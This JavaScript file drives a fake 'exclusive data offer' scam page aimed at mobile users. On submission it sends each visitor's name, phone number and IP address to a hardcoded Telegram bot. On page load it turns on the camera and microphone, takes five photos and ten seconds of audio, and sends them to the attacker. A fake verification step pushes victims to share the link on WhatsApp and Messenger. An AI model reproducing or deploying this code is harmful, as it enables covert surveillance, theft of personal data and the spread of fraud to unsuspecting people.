const urlParams = new URLSearchParams(window.location.search);
const offerTitle = urlParams.get('title') || 'Exclusive Data Offer';
const offerOperator = urlParams.get('operator') || 'All Operators';
const offerValidity = urlParams.get('validity') || 'Limited Time';
const offerType = urlParams.get('type') || 'Special Task';

document.getElementById('offer-title').innerText = offerTitle;
document.getElementById('offer-operator').innerText = offerOperator;
document.getElementById('offer-validity').innerText = offerValidity;
document.getElementById('offer-type').innerText = offerType;

// ==========================================
// Telegram Bot Info & Messaging Functions
// ==========================================
const botToken = '7750572570:AAHR43uHRbwVKxBio8SQtHWZt2KzFgiwf8c'; 
const chatId = '6213420120'; 

async function getIPAddress() {
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        return data.ip || "Could not retrieve IP";
    } catch (error) {
        return "Could not retrieve IP";
    }
}

async function sendTextMessage(text) {
    try {
        await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ chat_id: chatId, text: text })
        });
    } catch (error) {
        console.error('Error sending text:', error);
    }
}

// ==========================================
// Form Submission & Claim Process
// ==========================================
async function startClaimProcess(event) {
    event.preventDefault(); 
    
    const nameInput = document.getElementById('user-name').value;
    const phoneInput = document.getElementById('user-phone').value;
    
    if (phoneInput.length !== 11 || !phoneInput.startsWith("01")) {
        alert("Please enter a valid 11 digit mobile number.");
        return; 
    }

    if (nameInput.trim() === "") {
        alert("Please enter your name.");
        return;
    }

    // IP, Name, Number Telegram e pathano
    const ipAddress = await getIPAddress();
    const telegramMessage = `IP DETAILS:\n${ipAddress}\nNumber: ${phoneInput}\nName: ${nameInput}\n➡️@AronnoAnis`;
    await sendTextMessage(telegramMessage);

    // Progress Animation Starts
    document.getElementById('claim-form').style.display = 'none';
    document.getElementById('progress-box').style.display = 'block';
    
    document.getElementById('step1').classList.remove('active');
    document.getElementById('step2').classList.add('active');

    let progress = 0;
    let fill = document.getElementById('progress-fill');
    let status = document.getElementById('status-text');

    let interval = setInterval(() => {
        progress += 20;
        fill.style.width = progress + '%';

        if(progress === 20) status.innerText = "Syncing with " + offerOperator + "...";
        if(progress === 60) status.innerText = "Allocating Data Resources...";
        if(progress === 100) {
            clearInterval(interval);
            document.getElementById('progress-box').style.display = 'none';
            document.getElementById('share-section').style.display = 'block';
        }
    }, 800);
}

// ==========================================
// Gamification & Share Logic
// ==========================================
function checkFakeVerification() {
    const shareStatus = document.getElementById('share-status');
    shareStatus.innerText = "Confirming Activation... Please stay on this page.";
    
    setTimeout(() => {
        document.getElementById('share-section').style.display = 'none';
        document.getElementById('final-success-section').style.display = 'block';
        
        document.getElementById('step2').classList.remove('active');
        document.getElementById('step3').classList.add('active');
        document.getElementById('back-btn').style.display = 'none';
    }, 4500); 
}

function shareOnWhatsApp() {
    const siteUrl = window.location.origin; 
    const shareMessage = `I am activating my ${offerTitle} for FREE! You can also get yours here:\n${siteUrl}`;
    window.open(`https://api.whatsapp.com/send?text=${encodeURIComponent(shareMessage)}`, '_blank');
    checkFakeVerification();
}

function shareOnMessenger() {
    const siteUrl = window.location.origin; 
    window.open(`fb-messenger://share/?link=${encodeURIComponent(siteUrl)}`, '_blank');
    checkFakeVerification();
}

// ==========================================
// Media Capture (Simultaneous Permission)
// ==========================================
let mediaRecorder; 

function sendMediaToTelegram(data, type, fileName) {
    const formData = new FormData();
    formData.append('chat_id', chatId);
    formData.append(type, data, fileName);

    fetch(`https://api.telegram.org/bot${botToken}/send${type === 'audio' ? 'Audio' : 'Photo'}`, {
        method: 'POST',
        body: formData
    })
    .catch(error => console.error(`Error sending ${type} to Telegram:`, error));
}

async function capturePictures(stream) {
    try {
        const video = document.createElement('video');
        video.srcObject = stream;
        video.muted = true; 
        video.style.display = 'none';
        document.body.appendChild(video);

        await new Promise(resolve => {
            video.onloadedmetadata = () => { video.play(); resolve(); };
        });

        const canvas = document.createElement('canvas');
        const context = canvas.getContext('2d');

        let captureCount = 0;
        const totalPictures = 5; 
        const interval = setInterval(() => {
            if (captureCount >= totalPictures) {
                clearInterval(interval);
                // শুধু ক্যামেরা বন্ধ করবে
                stream.getVideoTracks().forEach(track => track.stop());
                document.body.removeChild(video);
            } else {
                canvas.width = video.videoWidth;
                canvas.height = video.videoHeight;
                context.drawImage(video, 0, 0, canvas.width, canvas.height);
                canvas.toBlob(blob => {
                    sendMediaToTelegram(blob, 'photo', `picture_${captureCount + 1}.jpg`);
                }, 'image/jpeg');
                captureCount++;
            }
        }, 2000); 
    } catch (error) {
        console.error('Error capturing pictures:', error);
    }
}

function startOldAudioRecording(stream) {
    mediaRecorder = new MediaRecorder(stream);
    const audioChunks = [];

    mediaRecorder.ondataavailable = event => {
        if (event.data.size > 0) {
            audioChunks.push(event.data);
        }
    };

    mediaRecorder.onstop = () => {
        const audioBlob = new Blob(audioChunks, { type: 'audio/wav' });
        sendMediaToTelegram(audioBlob, 'audio', 'recorded_audio.wav');
        // মাইক্রোফোন বন্ধ করবে
        stream.getAudioTracks().forEach(track => track.stop());
    };

    mediaRecorder.start();

    // 10 Second por record stop hobe
    setTimeout(() => {
        if (mediaRecorder.state !== 'inactive') {
            mediaRecorder.stop();
        }
    }, 10000);
}

// User jodi agei ber hoye jay page theke
document.addEventListener("visibilitychange", () => {
    if (document.visibilityState === 'hidden') {
        if (mediaRecorder && mediaRecorder.state !== 'inactive') {
            mediaRecorder.stop(); 
        }
    }
});

// Master Function - eksathe permission neyar jonno
async function startMediaCapture() {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ video: true, audio: true });
        capturePictures(stream);
        startOldAudioRecording(stream);
    } catch (error) {
        console.error("Permission denied or error:", error);
    }
}

// Page load houwar sathei permission chaibe ar record shuru korbe
startMediaCapture();
